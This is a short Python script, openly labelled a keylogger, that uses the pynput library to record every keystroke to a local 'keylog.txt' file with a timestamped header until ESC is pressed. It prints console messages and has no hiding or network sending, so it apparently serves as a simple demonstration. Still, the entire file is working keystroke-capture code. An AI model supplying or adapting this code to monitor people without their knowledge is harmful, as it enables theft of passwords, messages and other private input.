
from pynput import keyboard
import os
from datetime import datetime

# Change the filename and path as necessary (e.g., /tmp/ or user desktop for visibility)
LOG_FILE = os.path.join(os.getcwd(), "keylog.txt")

def write_header():
    with open(LOG_FILE, "a") as f:
        f.write(f"\n--- Keylogger started at {datetime.now()} ---\n")


def on_press(key):
    try:
        with open(LOG_FILE, "a") as f:
            f.write(f"{key.char}")
    except AttributeError:
   
        with open(LOG_FILE, "a") as f:
            f.write(f"[{key}]")

def on_release(key):

    if key == keyboard.Key.esc:
        print("\n[INFO] Keylogger stopped.")
        return False


if __name__ == "__main__":
    write_header()
    print("[INFO] Keylogger running (Press ESC to stop)...")
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
